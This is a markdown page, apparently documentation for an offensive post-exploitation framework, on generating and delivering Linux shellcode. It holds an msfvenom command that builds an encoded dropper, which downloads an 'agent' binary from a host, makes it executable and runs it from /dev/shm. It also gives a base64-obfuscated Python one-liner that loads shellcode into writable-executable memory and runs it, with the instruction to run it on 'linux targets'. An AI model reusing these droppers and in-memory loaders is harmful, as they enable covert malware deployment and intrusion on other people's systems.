<!-- vim-markdown-toc GFM -->

* [Shellcode](#shellcode)
    * [msfvenom](#msfvenom)
    * [Custom shellcode](#custom-shellcode)
* [Shellcode delivery](#shellcode-delivery)
    * [python](#python)
* [Thanks](#thanks)

<!-- vim-markdown-toc -->

## Shellcode

### msfvenom

You can use `linux/x64/exec` payload to generate a shellcode that executes `lwp-download`, `curl`, or `wget`, or even a `python` one liner

example:

```text
$ msfvenom -p linux/x64/exec CMD='lwp-download http://127.0.0.1/agent /dev/shm/agent && chmod 755 /dev/shm/agent && /dev/shm/agent' PrependFork=true -e x64/xor -b '\0' -f raw -o agent_dropper.bin
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x64/xor
x64/xor succeeded with size 175 (iteration=0)
x64/xor chosen with final size 175
Payload size: 175 bytes
Saved as: agent_dropper.bin
```

Normally `lwp-download` is installed in every Linux distribution, if not, try `python`

### Custom shellcode

I plan to write a shellcode that implements HTTP download within itself

Still learning, please submit a pull request if you want to help

## Shellcode delivery

emp3r0r's shellcode delivery methods come from [https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md](https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md)

### python

> **Python** is a very popular interpreted programming language and, unlike GDB, is **commonly found in many default Linux deployments**.
>
> Its functionality can be extended with many modules including  ***ctypes*** , which provides C compatible data types and allows calling functions in DLLs or shared libraries. In other words,  ***ctypes\* enables** the construction of a C-like script, combining the power of external libraries and **direct access to kernel syscalls**.
>
> To run our shellcode in memory with Python, our script has to:
>
> - **load the \*libc\***  library into the Python process
> - **mmap() a new W+X memory** region for the shellcode
> - **copy the shellcode** into a newly allocated buffer
> - make the buffer 'callable' (**casting**)
> - and **call the buffer**

To use this dropper:

```bash
# put your shellcode into shellcode.txt
❯ ./gen.py shellcode.txt
echo "exec('CiMhL3Vzci9iaW4vcHl0aG9uMgoKaW1wb3J0IGN0eXBlcwppbXBvcnQgc3lzCmZyb20gY3R5cGVzLnV0aWwgaW1wb3J0IGZpbmRfbGlicmFyeQoKUFJPVF9SRUFEID0gMHgwMQpQUk9UX1dSSVRFID0gMHgwMgpQUk9UX0VYRUMgPSAweDA0Ck1BUF9QUklWQVRFID0gMFgwMgpNQVBfQU5PTllNT1VTID0gMFgyMApFTk9NRU0gPSAtMQoKU0hFTExDT0RFID0gIlx4NDhceDMxXHhjOVx4NDhceDgxXHhlOVx4ZWZceGZmXHhmZlx4ZmZceDQ4XHg4ZFx4MDVceGVmXHhmZlx4ZmZceGZmXHg0OFx4YmJceDY4XHhkNVx4OTVceDNlXHg5NFx4OTJceDljXHgxYVx4NDhceDMxXHg1OFx4MjdceDQ4XHgyZFx4ZjhceGZmXHhmZlx4ZmZceGUyXHhmNFx4MDJceGVjXHhjZFx4MzFceDkxXHhkYVx4MTlceGRhXHgxY1x4ZGRceGRkXHgwZlx4NmJceGY4XHhhMFx4NDJceDY3XHhkMFx4ZmZceDA1XHhjY1x4MGJceGQ0XHhhMVx4NDdceGI3XHhmY1x4NTBceGJiXHhlMVx4ZjRceDFhXHgzYlx4OWRceDFjXHhkOVx4ZmNceGJmXHhmZlx4MWFceDY4XHg5ZFx4MWNceGQ4XHhjNlx4N2FceGQ0XHgxYVx4NjhceGQ1XHhmOVx4NDlceGU0XHhiZlx4ZjhceDc1XHgxZlx4YmJceGY5XHg1MVx4ZjVceGY2XHhiY1x4NzJceDFjXHhhMVx4ZTVceDA0XHhiYlx4YmRceGFkXHgyOFx4NWZceGZiXHhhNVx4MTBceGE0XHhiY1x4YWRceDM1XHgwOVx4YjJceGYwXHg1MFx4ZTBceGIyXHhmZFx4N2RceDBkXHhiYlx4ZTFceDFlXHhiMlx4YjRceGJjXHg3OVx4MDBceGI4XHhmYVx4NWFceGI0XHhhNVx4YTlceDJmXHg0OFx4YjRceGYyXHg1Ylx4ZmFceGU2XHhiY1x4M2NceDRlXHhmNVx4YmJceDExXHhmNVx4ZjVceGY5XHg3NFx4MWNceGQ1XHhjM1x4NjlceGRjXHgxYlx4N2FceDE1XHg2ZFx4ZDVceDk1XHgzZVx4OTRceDkyXHg5Y1x4MWEiCgpsaWJjID0gY3R5cGVzLkNETEwoZmluZF9saWJyYXJ5KCdjJykpCgptbWFwID0gbGliYy5tbWFwCm1tYXAuYXJndHlwZXMgPSBbY3R5cGVzLmNfdm9pZF9wLCBjdHlwZXMuY19zaXplX3QsCiAgICAgICAgICAgICAgICAgY3R5cGVzLmNfaW50LCBjdHlwZXMuY19pbnQsIGN0eXBlcy5jX2ludCwgY3R5cGVzLmNfc2l6ZV90XQptbWFwLnJlc3R5cGUgPSBjdHlwZXMuY192b2lkX3AKCnBhZ2Vfc2l6ZSA9IGN0eXBlcy5weXRob25hcGkuZ2V0cGFnZXNpemUoKQpzY19zaXplID0gbGVuKFNIRUxMQ09ERSkKbWVtX3NpemUgPSBwYWdlX3NpemUgKiAoMSArIHNjX3NpemUvcGFnZV9zaXplKQoKY3B0ciA9IG1tYXAoMCwgbWVtX3NpemUsIFBST1RfUkVBRCB8IFBST1RfV1JJVEUgfAogICAgICAgICAgICBQUk9UX0VYRUMsIE1BUF9QUklWQVRFIHwgTUFQX0FOT05ZTU9VUywKICAgICAgICAgICAgLTEsIDApCgppZiBjcHRyID09IEVOT01FTToKICAgIHN5cy5leGl0KCJtbWFwIikKCmlmIHNjX3NpemUgPD0gbWVtX3NpemU6CiAgICBjdHlwZXMubWVtbW92ZShjcHRyLCBTSEVMTENPREUsIHNjX3NpemUpCiAgICBzYyA9IGN0eXBlcy5DRlVOQ1RZUEUoY3R5cGVzLmNfdm9pZF9wLCBjdHlwZXMuY192b2lkX3ApCiAgICBjYWxsX3NjID0gY3R5cGVzLmNhc3QoY3B0ciwgc2MpCiAgICBjYWxsX3NjKE5vbmUpCg=='.decode('base64'))"|python

Run this one liner on your linux targets
```

TO BE CONTINUED

## Thanks

- [ikotler](https://github.com/ikotler/shellcode)
- [sektor7](https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md)

